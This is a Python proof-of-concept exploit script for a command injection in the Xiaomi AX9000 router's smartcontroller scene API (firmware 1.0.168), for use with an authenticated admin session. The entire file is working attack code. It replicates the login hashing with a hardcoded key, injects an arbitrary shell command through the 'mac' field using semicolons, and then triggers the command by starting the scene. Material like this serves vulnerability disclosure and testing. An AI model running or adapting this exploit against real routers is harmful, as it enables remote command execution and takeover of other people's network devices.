#!/usr/bin/env python3
"""HTTP PoC: Xiaomi AX9000 (RA70) 1.0.168 smartcontroller scene mac command injection.

Requires an authenticated administrator session (post-auth RCE).
Usage:
    python3 poc_http.py --target http://192.168.31.1 --password admin \
        --cmd 'id>/tmp/PWN_SMART_HTTP'
"""
import argparse
import hashlib
import json
import random
import time
import urllib.parse
import urllib.request

KEY = "a2ffa5c9be07488bbb04a3a47d3c5f6a"


def post(url, form, timeout=20):
    data = urllib.parse.urlencode(form).encode()
    req = urllib.request.Request(
        url, data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return r.read().decode("utf-8", "replace")


def login(base, username, password):
    nonce = "0__%d_%d" % (int(time.time()), random.randint(0, 9999))
    pwd_hash = hashlib.sha1(
        (nonce + hashlib.sha1((password + KEY).encode()).hexdigest()).encode()
    ).hexdigest()
    body = post(base + "/cgi-bin/luci/api/xqsystem/login", {
        "username": username, "logtype": "2", "nonce": nonce,
        "password": pwd_hash, "init": "0",
    })
    return json.loads(body).get("token", "")


def request_smartcontroller(base, token, obj):
    url = "%s/cgi-bin/luci/;stok=%s/api/xqsmarthome/request_smartcontroller" % (base, token)
    return post(url, {"payload": json.dumps(obj)})


def parse_id(body):
    try:
        j = json.loads(body)
        resp = j.get("response", "")
        if isinstance(resp, str) and resp:
            j = json.loads(resp)
        return j.get("id")
    except Exception:
        return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="Router base URL, e.g. http://192.168.31.1")
    ap.add_argument("--username", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--cmd", default="id>/tmp/PWN_SMART_HTTP",
                    help="Shell command injected via payload.mac")
    ap.add_argument("--scene-name", default="pwn")
    args = ap.parse_args()
    base = args.target.rstrip("/")

    token = login(base, args.username, args.password)
    print("TOKEN:", token)
    if not token:
        return

    scene = {
        "command": "scene_setting",
        "id": 11111,
        "name": args.scene_name,
        "action_list": [{
            "thirdParty": "xmrouter",
            "type": "normal_test",
            "name": args.scene_name,
            "keyName": args.scene_name,
            "payload": json.dumps({"command": "wan_block", "mac": ";" + args.cmd + ";"}),
            "delay": 0,
            "block": False,
        }],
    }
    print("=== scene_setting ===")
    out = request_smartcontroller(base, token, scene)
    print(out.strip()[:500])
    sid = parse_id(out)
    if sid is None:
        print("Failed to obtain scene id")
        return
    print("SCENE ID:", sid)

    print("=== scene_start ===")
    out2 = request_smartcontroller(base, token, {"command": "scene_start", "id": sid})
    print(out2.strip()[:500])
    print("Injected command:", args.cmd)


if __name__ == "__main__":
    main()
